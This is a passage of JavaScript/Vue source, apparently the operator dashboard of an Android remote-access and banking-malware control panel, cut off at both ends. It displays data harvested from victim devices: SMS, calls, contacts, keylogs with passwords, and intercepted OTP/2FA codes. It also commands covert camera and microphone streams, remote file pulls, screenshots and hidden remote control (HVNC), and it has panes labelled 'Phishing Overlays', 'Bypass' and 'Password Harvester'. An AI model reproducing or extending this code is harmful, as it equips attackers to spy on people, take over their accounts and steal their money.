  () => ['From/To', 'Body', 'Date', 'Type'],
  r => (r?.data || []).slice(0,500).map(s => [
    esc(s.address || s.from || '?'),
    esc((s.body || s.text || '').slice(0, 140)),
    fmtTs(s.date ? Math.floor(s.date/1000) : null),
    s.type==1 ? 'Inbox' : s.type==2 ? 'Sent' : String(s.type||'?'),
  ]),
  { fetchCmd: 'GET_SMS_LIST', fetchLabel: 'Fetch SMS', emptyIcon: '💬', eventName: 'nx:sms' }
);

const CallsTab = makeTableTab(
  id => `/api/devices/${id}/calls`,
  () => ['Number', 'Name', 'Duration', 'Date', 'Type'],
  r => {
    const typeMap = { 1:'📥 Incoming', 2:'📤 Outgoing', 3:'❌ Missed', 5:'🔇 Rejected' };
    return (r?.data || []).slice(0,500).map(c => [
      esc(c.number || c.phone_no || '?'),
      esc(c.name   || '—'),
      `${c.duration||0}s`,
      fmtTs(c.date ? Math.floor(c.date/1000) : null),
      typeMap[c.type] || String(c.type||'?'),
    ]);
  },
  { fetchCmd: 'GET_CALL_LOGS', fetchLabel: 'Fetch Calls', emptyIcon: '📞', eventName: 'nx:calls' }
);

const ContactsTab = makeTableTab(
  id => `/api/devices/${id}/contacts`,
  () => ['Name', 'Phone', 'Email'],
  r => (r?.data || []).slice(0,1000).map(c => [
    esc(c.name || c.display_name || '?'),
    esc(c.phone || c.number || '—'),
    esc(c.email || '—'),
  ]),
  { fetchCmd: 'GET_CONTACTS', fetchLabel: 'Fetch Contacts', emptyIcon: '👤', eventName: 'nx:contacts' }
);

const AppsTab = makeTableTab(
  id => `/api/devices/${id}/apps`,
  () => ['App Name', 'Package', 'System'],
  r => (r?.data || []).slice(0,1000).map(a => [
    esc(a.name || a.label || '?'),
    `<span class="mono" style="font-size:10px">${esc(a.package || a.packageName || '—')}</span>`,
    a.system ? '⚙' : '—',
  ]),
  { fetchCmd: 'GET_INSTALLED_APPS', fetchLabel: 'Fetch Apps', emptyIcon: '📱', eventName: 'nx:apps' }
);

const AccountsTab = makeTableTab(
  id => `/api/devices/${id}/accounts`,
  () => ['Account', 'Type'],
  r => (r?.data || []).slice(0,500).map(a => [
    esc(a.name || a.email || a.account || '?'),
    esc(a.type || a.accountType || '—'),
  ]),
  { fetchCmd: 'GET_ACCOUNTS', fetchLabel: 'Fetch Accounts', emptyIcon: '👥', eventName: 'nx:accounts' }
);

// ── KeylogTab ─────────────────────────────────────────────────────────────────
const KeylogTab = {
  template: `
    <div class="tab-scroll">
      <div class="tab-toolbar">
        <button class="btn btn-ghost btn-sm" @click="load()">🔄 Refresh</button>
        <label style="display:flex;align-items:center;gap:6px;font-size:11px;color:#555;cursor:pointer">
          <input type="checkbox" v-model="showPass"> Show passwords
        </label>
      </div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">⌨️</div><div class="es-text">No keylogs yet</div>
      </div>
      <div v-else>
        <div v-for="r in rows" :key="r.id" :class="['kl-entry', { 'kl-pass': r.is_password }]">
          <span class="kl-ts">{{ fmt(r.ts) }}</span>
          <span class="kl-app">{{ r.app || r.pkg || '?' }}</span>
          <span class="kl-text">{{ r.is_password && !showPass ? '●'.repeat(Math.min((r.text||'').length,16)) : (r.text||'') }}</span>
        </div>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const loading  = ref(true);
    const rows     = ref([]);
    const showPass = ref(false);
    const fmt      = ts => fmtTs(ts);
    async function load() {
      loading.value = true;
      try { rows.value = await api(`/api/devices/${props.devId}/keylogs?limit=500`); } catch {}
      loading.value = false;
    }
    onMounted(load);
    const handler = e => { if (e.detail?.id === props.devId) load(); };
    document.addEventListener('nx:keylog', handler);
    onUnmounted(() => document.removeEventListener('nx:keylog', handler));
    return { loading, rows, showPass, fmt, load };
  }
};

// ── LocationTab ───────────────────────────────────────────────────────────────
const LocationTab = {
  template: `
    <div class="tab-scroll p-14">
      <div class="tab-toolbar">
        <button class="btn btn-primary btn-sm" @click="fetchLoc()">📡 Fetch Location</button>
        <button class="btn btn-ghost btn-sm" @click="load()">🔄 Refresh</button>
      </div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">📍</div><div class="es-text">No location data — click Fetch</div>
      </div>
      <template v-else>
        <div class="card" style="padding:12px 14px;margin-bottom:12px">
          <div class="flex gap-8" style="flex-wrap:wrap">
            <div><div class="text-dim" style="font-size:10px">LAT</div><div class="mono">{{ last.lat.toFixed(6) }}</div></div>
            <div><div class="text-dim" style="font-size:10px">LNG</div><div class="mono">{{ last.lng.toFixed(6) }}</div></div>
            <div v-if="last.accuracy"><div class="text-dim" style="font-size:10px">ACC</div><div>{{ last.accuracy }}m</div></div>
            <div v-if="last.address"><div class="text-dim" style="font-size:10px">ADDR</div><div>{{ last.address }}</div></div>
          </div>
          <div style="margin-top:10px">
            <a :href="mapUrl" target="_blank" class="btn btn-primary btn-sm" style="text-decoration:none">🗺 Open in Map</a>
          </div>
        </div>
        <table class="nx-table">
          <thead><tr><th>Time</th><th>Lat</th><th>Lng</th><th>Accuracy</th></tr></thead>
          <tbody>
            <tr v-for="r in rows.slice(0,50)" :key="r.ts">
              <td>{{ fmt(r.ts) }}</td>
              <td class="mono">{{ r.lat.toFixed(6) }}</td>
              <td class="mono">{{ r.lng.toFixed(6) }}</td>
              <td>{{ r.accuracy ? r.accuracy+'m' : '—' }}</td>
            </tr>
          </tbody>
        </table>
      </template>
    </div>`,
  props: ['devId'],
  setup(props) {
    const loading = ref(true);
    const rows    = ref([]);
    const last    = computed(() => rows.value[0]);
    const mapUrl  = computed(() => last.value
      ? `https://www.openstreetmap.org/?mlat=${last.value.lat}&mlon=${last.value.lng}#map=15/${last.value.lat}/${last.value.lng}`
      : '#');
    const fmt = ts => fmtTs(ts);
    async function load() {
      loading.value = true;
      try { rows.value = await api(`/api/devices/${props.devId}/location`); } catch {}
      loading.value = false;
    }
    async function fetchLoc() {
      sendCmd(props.devId, 'GET_LOCATION', {});
      toast('Requesting location…', 'info');
      await new Promise(res => setTimeout(res, 2500));
      await load();
    }
    onMounted(load);
    const h = e => { if (e.detail?.id === props.devId) load(); };
    document.addEventListener('nx:location', h);
    onUnmounted(() => document.removeEventListener('nx:location', h));
    return { loading, rows, last, mapUrl, fmt, load, fetchLoc };
  }
};

// ── FilesTab ──────────────────────────────────────────────────────────────────
const FilesTab = {
  template: `
    <div class="tab-scroll">
      <!-- Toolbar -->
      <div class="tab-toolbar">
        <button class="btn btn-primary btn-sm" @click="fetchDir(currentPath)" :disabled="loading">
          {{ loading ? '⏳' : '📡 Fetch' }}
        </button>
        <button class="btn btn-ghost btn-sm" @click="goUp()" :disabled="!canGoUp">← Up</button>
        <!-- Path breadcrumb -->
        <div class="file-path mono">
          <span v-for="(seg,i) in pathSegments" :key="i"
                class="path-seg"
                @click="navigateTo(seg.path)"
                :class="{ last: i === pathSegments.length-1 }">
            {{ seg.label }}{{ i < pathSegments.length-1 ? ' / ' : '' }}
          </span>
        </div>
      </div>

      <!-- State -->
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div><div class="es-text">Loading…</div></div>
      <div v-else-if="error" class="empty-state"><div class="es-text text-red">{{ error }}</div></div>
      <div v-else-if="!entries.length" class="empty-state">
        <div class="es-icon">📂</div>
        <div class="es-text">Empty or click Fetch to load</div>
      </div>

      <!-- File listing -->
      <div v-else class="file-list">
        <div class="file-list-header">
          <span>Name</span><span>Size</span><span>Type</span><span>Actions</span>
        </div>
        <div v-for="f in entries" :key="f.path || f.name"
             :class="['file-row', { dir: f.is_dir }]"
             @dblclick="f.is_dir ? navigateTo(f.path) : null">
          <span class="file-icon">{{ f.is_dir ? '📁' : fileIcon(f.name) }}</span>
          <span class="file-name" :title="f.path || f.name">{{ f.name }}</span>
          <span class="file-size">{{ f.is_dir ? '—' : fmtSize(f.size) }}</span>
          <span class="file-type mono" style="font-size:9px;color:#555">{{ fileExt(f.name) }}</span>
          <span class="file-actions">
            <button v-if="f.is_dir" class="btn btn-ghost btn-xs" @click="navigateTo(f.path)">Open</button>
            <button v-else class="btn btn-ghost btn-xs" @click="downloadFile(f)">⬇ Pull</button>
          </span>
        </div>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const loading     = ref(false);
    const error       = ref('');
    const entries     = ref([]);
    const currentPath = ref('/sdcard');

    const canGoUp = computed(() => currentPath.value !== '/' && currentPath.value !== '');

    const pathSegments = computed(() => {
      const parts = currentPath.value.split('/').filter(Boolean);
      const segs  = [{ label: '/', path: '/' }];
      let built = '';
      for (const p of parts) {
        built += '/' + p;
        segs.push({ label: p, path: built });
      }
      return segs;
    });

    function fileExt(name) {
      const dot = (name || '').lastIndexOf('.');
      return dot >= 0 ? name.slice(dot+1).toLowerCase() : '';
    }

    function fileIcon(name) {
      const ext = fileExt(name);
      const icons = {
        jpg:'🖼', jpeg:'🖼', png:'🖼', gif:'🖼', bmp:'🖼', webp:'🖼',
        mp4:'🎬', avi:'🎬', mkv:'🎬', mov:'🎬',
        mp3:'🎵', aac:'🎵', ogg:'🎵', wav:'🎵',
        pdf:'📄', doc:'📝', docx:'📝', txt:'📝', xls:'📊', xlsx:'📊',
        apk:'📦', zip:'🗜', rar:'🗜', tar:'🗜',
        db:'🗄', sqlite:'🗄',
      };
      return icons[ext] || '📄';
    }

    async function fetchDir(path) {
      loading.value = true; error.value = '';
      currentPath.value = path || '/sdcard';
      // Send command to APK
      sendCmd(props.devId, 'GET_FILE_LIST', { path: currentPath.value });
      // Wait for response via nx:files event (or 3s timeout)
      await new Promise(res => setTimeout(res, 2500));
      // Load from DB
      try {
        const r = await api(`/api/devices/${props.devId}/files?path=${encodeURIComponent(currentPath.value)}`);
        entries.value = (r?.data || []).sort((a, b) => {
          if (a.is_dir !== b.is_dir) return a.is_dir ? -1 : 1;
          return (a.name||'').localeCompare(b.name||'');
        });
      } catch (e) { error.value = e.message; }
      loading.value = false;
    }

    function navigateTo(path) { fetchDir(path); }

    function goUp() {
      const parts = currentPath.value.split('/').filter(Boolean);
      parts.pop();
      navigateTo('/' + parts.join('/') || '/');
    }

    async function downloadFile(f) {
      // Request APK to pull/upload the file
      sendCmd(props.devId, 'GET_FILE', { path: f.path || `${currentPath.value}/${f.name}` });
      toast(`Pulling ${f.name}…`, 'info');
    }

    // Listen for file updates
    const handler = e => { if (e.detail?.id === props.devId) fetchDir(currentPath.value); };
    document.addEventListener('nx:files', handler);
    onUnmounted(() => document.removeEventListener('nx:files', handler));

    // Don't auto-fetch on mount — user must press Fetch
    onMounted(() => { loading.value = false; });

    return {
      loading, error, entries, currentPath, canGoUp, pathSegments,
      fmtSize, fileIcon, fileExt, fetchDir, navigateTo, goUp, downloadFile
    };
  }
};

// ── NotifTab ──────────────────────────────────────────────────────────────────
const NotifTab = {
  template: `
    <div class="tab-scroll">
      <div class="tab-toolbar">
        <button class="btn btn-ghost btn-sm" @click="load()">🔄 Refresh</button>
      </div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">🔔</div><div class="es-text">No notifications</div>
      </div>
      <table v-else class="nx-table">
        <thead><tr><th>Time</th><th>App</th><th>Title</th><th>Text</th><th>OTP</th></tr></thead>
        <tbody>
          <tr v-for="r in rows" :key="r.id" :style="r.is_otp ? 'background:rgba(224,184,74,0.05)' : ''">
            <td>{{ fmt(r.ts) }}</td>
            <td>{{ r.app || '?' }}</td>
            <td>{{ r.title || '' }}</td>
            <td style="max-width:200px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">{{ r.text || '' }}</td>
            <td><span v-if="r.is_otp" class="text-yellow mono">{{ r.otp_code }}</span></td>
          </tr>
        </tbody>
      </table>
    </div>`,
  props: ['devId'],
  setup(props) {
    const loading = ref(true);
    const rows    = ref([]);
    const fmt     = ts => fmtTs(ts);
    async function load() {
      loading.value = true;
      try { rows.value = await api(`/api/notifications?dev_id=${props.devId}&limit=200`); } catch {}
      loading.value = false;
    }
    onMounted(load);
    const h = e => { if (e.detail?.id === props.devId) load(); };
    document.addEventListener('nx:notif', h);
    onUnmounted(() => document.removeEventListener('nx:notif', h));
    return { loading, rows, fmt, load };
  }
};

// ── SsTab ─────────────────────────────────────────────────────────────────────
const SsTab = {
  template: `
    <div class="tab-scroll">
      <div class="tab-toolbar">
        <button class="btn btn-primary btn-sm" @click="snap()">📷 Take Snap</button>
        <button class="btn btn-ghost btn-sm" @click="load()">🔄 Refresh</button>
      </div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">📷</div><div class="es-text">No screenshots — click Take Snap</div>
      </div>
      <div v-else id="ss-grid">
        <div v-for="r in rows" :key="r.id" class="ss-thumb" @click="view(r.id)">
          <img :src="'/api/screenshots/'+r.id+'/thumb'" loading="lazy" @error="e => e.target.style.display='none'">
          <div class="ss-ts">{{ fmt(r.ts) }}</div>
        </div>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const loading = ref(true);
    const rows    = ref([]);
    const fmt     = ts => fmtTs(ts);
    async function load() {
      loading.value = true;
      try { rows.value = await api(`/api/screenshots?dev_id=${props.devId}`); } catch {}
      loading.value = false;
    }
    function snap() {
      sendCmd(props.devId, 'SNAP_SCREEN', {});
      setTimeout(load, 2500);
    }
    async function view(id) {
      try {
        const r = await api(`/api/screenshots/${id}`);
        openModal('Screenshot', `<img src="${r.data}" style="max-width:100%;border-radius:6px">`, [
          { label:'⬇ Download', cls:'btn-primary', fn() { const a = document.createElement('a'); a.href = r.data; a.download = `ss_${id}.jpg`; a.click(); } },
          { label:'🗑 Delete',  cls:'btn-danger',  async fn() { await api(`/api/screenshots/${id}`,'DELETE'); closeModal(); load(); } },
        ]);
      } catch(e) { toast(e.message, 'error'); }
    }
    onMounted(load);
    const h = e => { if (e.detail?.id === props.devId) load(); };
    document.addEventListener('nx:ss_new', h);
    onUnmounted(() => document.removeEventListener('nx:ss_new', h));
    return { loading, rows, fmt, load, snap, view };
  }
};

// ── CameraTab ─────────────────────────────────────────────────────────────────
const CameraTab = {
  template: `
    <div class="tab-scroll p-14">
      <div class="camera-panel">
        <div class="camera-controls">
          <button :class="['btn btn-sm', streaming ? 'btn-danger' : 'btn-primary']" @click="toggle()">
            {{ streaming ? '⏹ Stop Camera' : '▶ Start Camera' }}
          </button>
          <button class="btn btn-ghost btn-sm" @click="flip()">🔄 Flip ({{ facing }})</button>
        </div>
        <div class="camera-view">
          <div v-if="!streaming" class="empty-state" style="height:100%">
            <div class="es-icon">📸</div>
            <div class="es-text">Camera not streaming</div>
          </div>
          <canvas v-show="streaming" ref="canvasEl" class="camera-canvas"></canvas>
        </div>
        <div v-if="streaming" class="camera-info">
          <span class="text-green">● LIVE</span>
          <span class="text-dim" style="margin-left:8px">{{ fps }} fps</span>
        </div>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const streaming = ref(false);
    const facing    = ref('front');
    const fps       = ref(0);
    const canvasEl  = ref(null);
    let ctx = null, frameCount = 0, fpsTimer = null;

    function toggle() {
      if (streaming.value) {
        sendCmd(props.devId, 'TOGGLE_CAMERA', { enabled: false });
        streaming.value = false;
        if (fpsTimer) { clearInterval(fpsTimer); fpsTimer = null; }
      } else {
        sendCmd(props.devId, 'TOGGLE_CAMERA', { enabled: true });
        streaming.value = true;
        fpsTimer = setInterval(() => { fps.value = frameCount; frameCount = 0; }, 1000);
      }
    }

    function flip() {
      facing.value = facing.value === 'front' ? 'back' : 'front';
      sendCmd(props.devId, 'SWITCH_CAMERA', { camera: facing.value, facing: facing.value });
    }

    function handleFrame(e) {
      if (e.detail?.id !== props.devId || !streaming.value) return;
      const frameData = e.detail?.data?.frame;
      if (!frameData) return;
      if (!ctx && canvasEl.value) ctx = canvasEl.value.getContext('2d');
      if (!ctx) return;
      const img   = new Image();
      img.onload  = () => {
        if (canvasEl.value) {
          canvasEl.value.width  = img.naturalWidth  || 360;
          canvasEl.value.height = img.naturalHeight || 640;
          ctx.drawImage(img, 0, 0);
          frameCount++;
        }
      };
      img.src = `data:image/jpeg;base64,${frameData}`;
    }

    document.addEventListener('nx:cam', handleFrame);
    onUnmounted(() => {
      document.removeEventListener('nx:cam', handleFrame);
      if (fpsTimer) clearInterval(fpsTimer);
    });

    return { streaming, facing, fps, canvasEl, toggle, flip };
  }
};

// ── MicTab ────────────────────────────────────────────────────────────────────
const MicTab = {
  template: `
    <div class="tab-scroll p-14">
      <div class="mic-panel">
        <div class="mic-controls">
          <button :class="['btn btn-sm', streaming ? 'btn-danger' : 'btn-primary']" @click="toggle()">
            {{ streaming ? '⏹ Stop Mic' : '🎙 Start Mic' }}
          </button>
        </div>
        <div class="mic-visualizer">
          <canvas ref="vizEl" width="400" height="80" class="mic-viz-canvas"></canvas>
        </div>
        <div v-if="streaming" style="text-align:center;margin-top:8px">
          <span class="text-green">● RECORDING</span>
          <span class="text-dim" style="margin-left:8px">Chunks: {{ chunkCount }}</span>
        </div>
        <div v-if="!streaming" class="empty-state" style="margin-top:20px">
          <div class="es-icon">🎙</div><div class="es-text">Microphone not streaming</div>
        </div>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const streaming  = ref(false);
    const chunkCount = ref(0);
    const vizEl      = ref(null);
    let ctx = null;

    function toggle() {
      streaming.value = !streaming.value;
      sendCmd(props.devId, 'TOGGLE_MICROPHONE', { enabled: streaming.value });
      if (!streaming.value) chunkCount.value = 0;
    }

    function handleChunk(e) {
      if (e.detail?.id !== props.devId || !streaming.value) return;
      chunkCount.value++;
      if (!ctx && vizEl.value) ctx = vizEl.value.getContext('2d');
      if (!ctx) return;
      ctx.fillStyle = '#0d0d1a';
      ctx.fillRect(0, 0, 400, 80);
      const bars = 50, w = 400 / bars;
      ctx.fillStyle = '#3dba7a';
      for (let i = 0; i < bars; i++) {
        const h = Math.random() * 60 + 5;
        ctx.fillRect(i * w + 1, (80 - h) / 2, w - 2, h);
      }
    }

    document.addEventListener('nx:mic', handleChunk);
    onUnmounted(() => document.removeEventListener('nx:mic', handleChunk));
    return { streaming, chunkCount, vizEl, toggle };
  }
};


// ── LyTab — Accessibility Tree / Screen Reader ───────────────────────────────
const LyTab = {
  template: `
    <div class="tab-scroll" style="padding:0;position:relative;overflow:hidden;height:100%">
      <div class="ly-toolbar">
        <button :class="['btn btn-xs', polling ? 'btn-danger' : 'btn-primary']" @click="togglePoll()">
          {{ polling ? '⏹ Stop' : '▶ Start' }} LY Reader
        </button>
        <button class="btn btn-ghost btn-xs" @click="snapshot()">📸 Snap</button>
        <span v-if="polling" class="text-green" style="font-size:11px;margin-left:6px">● LIVE</span>
        <span v-else class="text-dim" style="font-size:11px;margin-left:6px">paused</span>
      </div>
      <div ref="lyContainerEl" style="position:absolute;inset:34px 0 0 0;"></div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const lyContainerEl = ref(null);
    const polling       = ref(false);
    let reader          = null;

    function sendFn(obj) { sendCmd(obj.target || props.devId, obj.cmd, obj.args || {}); }

    onMounted(() => {
      if (!lyContainerEl.value) return;
      const dev = S.devices[props.devId] || {};
      const sw  = dev.info?.screen_w || 1080;
      const sh  = dev.info?.screen_h || 1920;
      reader = new LyReader(lyContainerEl.value, props.devId, sendFn, sw, sh);
      document.addEventListener('nx:hierarchy', onHierarchy);
      let _ro = new ResizeObserver(() => reader?.onResize());
      _ro.observe(lyContainerEl.value);
    });

    onUnmounted(() => {
      reader?.stopPolling();
      reader?.destroy();
      reader = null;
      document.removeEventListener('nx:hierarchy', onHierarchy);
      _ro?.disconnect();
      polling.value = false;
    });

    function onHierarchy(e) {
      if (!reader) return;
      const msg = e.detail;
      if (msg.id && msg.id !== props.devId) return;
      const payload = msg.data ?? msg.hierarchy ?? msg;
      reader.update(payload);
    }

    function onResize() { reader?.onResize(); }

    function togglePoll() {
      if (!reader) return;
      if (polling.value) { reader.stopPolling(); polling.value = false; }
      else               { reader.startPolling(700); polling.value = true; }
    }

    function snapshot() { sendCmd(props.devId, 'REQUEST_HIERARCHY', {}); }

    return { lyContainerEl, polling, togglePoll, snapshot };
  }
};

// ── OTP Pane ──────────────────────────────────────────────────────────────────
const OTPPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>OTP / 2FA Intercepts</span>
        <button class="btn btn-ghost btn-xs" @click="clear()">Clear</button>
      </div>
      <div class="otp-list">
        <div v-if="!otps.length" class="empty-state" style="height:100%">
          <div class="es-icon">🔑</div><div class="es-text">No OTPs intercepted yet</div>
        </div>
        <div v-for="o in otps.slice(0,100)" :key="o.otp+o.ts" class="otp-card">
          <div class="otp-code">{{ o.otp }}</div>
          <div class="otp-meta">
            <div class="otp-app">{{ o.app || '?' }}{{ o.title ? ' · '+o.title : '' }}</div>
            <div class="otp-dev">{{ name(o.id || o.dev_id) }}</div>
          </div>
          <button class="otp-copy" @click="copy(o.otp)">Copy</button>
        </div>
      </div>
    </div>`,
  setup() {
    const otps = computed(() => S.otps);
    const name = id => devName(id);
    function clear() { S.otps = []; S.otpCount = 0; }
    function copy(t) { navigator.clipboard.writeText(t).then(() => toast('Copied!', 'success')); }
    return { otps, name, clear, copy };
  }
};

// ── Feed Pane ─────────────────────────────────────────────────────────────────
const FeedPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>Live Event Feed</span>
        <button class="btn btn-ghost btn-xs" @click="S.feed=[]">Clear</button>
      </div>
      <div class="feed-list">
        <div v-if="!feed.length" class="empty-state">
          <div class="es-icon">⚡</div><div class="es-text">Waiting for events…</div>
        </div>
        <div v-for="(f,i) in feed.slice(0,200)" :key="i" class="feed-item">
          <span class="feed-ts">{{ f.ts }}</span>
          <span class="feed-dev">{{ name(f.devId) }}</span>
          <span class="feed-icon">{{ f.icon }}</span>
          <span :class="['feed-text', f.color ? 'text-'+f.color : '']">{{ f.text }}</span>
        </div>
      </div>
    </div>`,
  setup() {
    const feed = computed(() => S.feed);
    const name = id => devName(id);
    return { feed, name, S };
  }
};

// ── Keylogs Global Pane ───────────────────────────────────────────────────────
const KeylogsPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>All Keylogs</span>
        <button class="btn btn-ghost btn-xs" @click="load()">🔄</button>
      </div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">⌨️</div><div class="es-text">No keylogs yet</div>
      </div>
      <div v-else class="nx-table-wrap">
        <table class="nx-table">
          <thead><tr><th>Time</th><th>Device</th><th>App</th><th>Text</th></tr></thead>
          <tbody>
            <tr v-for="r in rows" :key="r.id">
              <td>{{ fmt(r.ts) }}</td>
              <td class="mono text-dim" style="font-size:10px">{{ name(r.dev_id) }}</td>
              <td>{{ r.app || r.pkg || '?' }}</td>
              <td class="mono">{{ r.is_password ? '●●●●' : (r.text||'').slice(0,120) }}</td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>`,
  setup() {
    const loading = ref(true);
    const rows    = ref([]);
    const fmt     = ts => fmtTs(ts);
    const name    = id => devName(id);
    async function load() {
      loading.value = true;
      try { rows.value = await api('/api/keylogs?limit=500'); } catch {}
      loading.value = false;
    }
    onMounted(load);
    return { loading, rows, fmt, name, load };
  }
};

// ── Detections Pane ───────────────────────────────────────────────────────────
const DetectionsPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar"><span>App Detections</span><button class="btn btn-ghost btn-xs" @click="load()">🔄</button></div>
      <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
      <div v-else-if="!rows.length" class="empty-state">
        <div class="es-icon">💳</div><div class="es-text">No financial apps detected yet</div>
      </div>
      <div v-else class="nx-table-wrap">
        <table class="nx-table">
          <thead><tr><th>Device</th><th>App</th><th>Package</th><th>Category</th><th>Country</th></tr></thead>
          <tbody>
            <tr v-for="r in rows" :key="r.dev_id+r.package">
              <td class="mono text-dim" style="font-size:10px">{{ name(r.dev_id) }}</td>
              <td>{{ r.name || '?' }}</td>
              <td class="mono" style="font-size:10px">{{ r.package || '' }}</td>
              <td><span :class="r.category==='financial' ? 'text-yellow' : 'text-blue'">{{ r.category }}</span></td>
              <td>{{ r.country || '—' }}</td>
            </tr>
          </tbody>
        </table>
      </div>
    </div>`,
  setup() {
    const loading = ref(true);
    const rows    = ref([]);
    const name    = id => devName(id);
    async function load() {
      loading.value = true;
      try { rows.value = await api('/api/detections'); } catch {}
      loading.value = false;
    }
    onMounted(load);
    return { loading, rows, name, load };
  }
};

// ── HVNC Pane — with V2/DUPLO mode selector ───────────────────────────────────
const HVNCPane = {
  template: `
    <div class="pane-inner">
      <div class="hvnc-toolbar">
        <button class="btn btn-ghost btn-sm" @click="back()">← Back</button>
        <span class="hvnc-title">{{ title }}</span>
        <span style="flex:1"></span>
        <!-- Mode pills (mirror what's inside hvnc.js; drive state via hvncMode) -->
        <div style="display:flex;gap:4px;align-items:center">
          <button v-for="m in modes" :key="m.val"
                  :class="['btn btn-sm', hvncMode === m.val ? 'btn-primary' : 'btn-ghost']"
                  @click="setMode(m.val)">{{ m.label }}</button>
        </div>
        <button v-if="devId && !running" class="btn btn-success btn-sm" @click="doStart()">▶ Start</button>
        <button v-if="running"           class="btn btn-danger  btn-sm" @click="doStop()">⏹ Stop</button>
      </div>
      <div ref="containerEl" class="hvnc-inner"></div>
    </div>`,
  setup() {
    const containerEl = ref(null);
    const devId       = computed(() => S.selected);
    const hvncMode    = computed(() => S.hvncMode);
    const running     = ref(false);
    const title       = computed(() => devId.value ? `HVNC — ${devName(devId.value)}` : 'HVNC Viewer');
    const modes       = [
      { val:'vnc',   label:'VNC'  },
      { val:'v2',    label:'V2'   },
      { val:'duplo', label:'DUPLO'},
      { val:'radar', label:'Ly'   },
    ];

    function setMode(m) {
      S.hvncMode = m;
      if (window._hvncViewer) {
        window._hvncViewer.stop();
        running.value = false;
        // Brief pause then HVNCViewer internal mode buttons sync automatically
        // on next start() call
      }
    }

    function buildViewer() {
      if (!containerEl.value || !devId.value) return;
      if (window._hvncViewer) { window._hvncViewer.destroy(); window._hvncViewer = null; }
      const dev  = S.devices[devId.value] || {};
      const info = dev.info || {};
      window._hvncViewer = new HVNCViewer(containerEl.value, devId.value, sendWS, {
        frameW:  info.hvnc_w   || 360,
        frameH:  info.hvnc_h   || 720,
        screenW: info.screen_w || 1080,
        screenH: info.screen_h || 1920,
      });
    }

    function doStart() {
      if (!window._hvncViewer) buildViewer();
      if (!window._hvncViewer) return;
      window._hvncViewer.stop();
      // Sync mode from S.hvncMode to viewer via mode button click
      const modeBtn = containerEl.value?.querySelector(`._hvmode[data-mode="${S.hvncMode}"]`);
      if (modeBtn) modeBtn.click();
      window._hvncViewer.start();
      running.value = true;
    }

    function doStop() {
      if (window._hvncViewer) window._hvncViewer.stop();
      running.value = false;
    }

    watch(() => S.activePane, (pane) => {
      if (pane === 'hvnc' && devId.value) {
        nextTick(() => buildViewer());
      } else if (pane !== 'hvnc') {
        doStop();
      }
    });

    function back()  { S.activePane = 'devices'; }

    onUnmounted(() => {
      doStop();
      if (window._hvncViewer) { window._hvncViewer.destroy(); window._hvncViewer = null; }
    });

    return { containerEl, devId, title, hvncMode, modes, running, setMode, doStart, doStop, back };
  }
};

// ── Overlays Pane ─────────────────────────────────────────────────────────────
const OverlaysPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar"><span>Phishing Overlays</span></div>
      <div class="p-14">
        <div class="empty-state" style="height:200px">
          <div class="es-icon">🎭</div><div class="es-text">Overlay library</div>
        </div>
      </div>
    </div>`
};

// ── Bypass Pane ───────────────────────────────────────────────────────────────
const BypassPane = {
  template: `
    <div class="pane-inner">
      <div v-if="!devId" class="empty-state" style="height:100%">
        <div class="es-icon">🔓</div>
        <div class="es-text">Select a device first, then open Bypass from device detail</div>
      </div>
      <div v-else id="bypass-host" style="flex:1;overflow:auto"></div>
    </div>`,
  setup() {
    const devId = computed(() => S.selected);
    watch(() => S.activePane, (pane) => {
      if (pane === 'bypass' && devId.value && typeof BypassPanel !== 'undefined')
        nextTick(() => BypassPanel.open(devId.value));
    });
    const h = e => { if (typeof BypassPanel !== 'undefined') BypassPanel.onWsMessage(e.detail); };
    document.addEventListener('nx:bypass', h);
    onUnmounted(() => document.removeEventListener('nx:bypass', h));
    return { devId };
  }
};

// ── Devices Pane ──────────────────────────────────────────────────────────────
const DevicesPane = {
  template: `
    <div class="devices-pane">
      <DeviceList /><DeviceDetail />
    </div>`,
  components: { DeviceList, DeviceDetail }
};

// ═══════════════════════════════════════════════════════════════════════════
//  v2.1 PANES — Password Harvester · Secrets · Backups · Settings
// ═══════════════════════════════════════════════════════════════════════════

// ── Password Harvester Pane ───────────────────────────────────────────────────
const PasswordsPane = {
  template: `
    <div class="pane-inner">
      <div class="pane-toolbar">
        <span>🔐 Password Harvester</span>
        <select v-model="devId" class="form-input" style="max-width:230px" @change="reloadAll()">
          <option value="">— select device —</option>
          <option v-for="d in devList" :key="d.id" :value="d.id">{{ name(d.id) }}{{ d.online ? ' ●' : '' }}</option>
        </select>
        <input v-model="q" class="form-input" placeholder="Search app / user / password…" style="max-width:220px" @keyup.enter="load()">
        <button class="btn btn-ghost btn-xs" @click="load()">🔄</button>
        <button class="btn btn-primary btn-xs" :disabled="!devId" @click="sync()">⬇ Sync from device</button>
      </div>

      <div v-if="pending.length" class="nx-panel-block" style="border-bottom:1px solid var(--border,#1a1a2e)">
        <div class="nx-panel-title">🔓 Pending unlock — password needed</div>
        <div v-for="r in pending" :key="r.id" class="nx-pending-row">
          <div style="flex:1;min-width:160px">
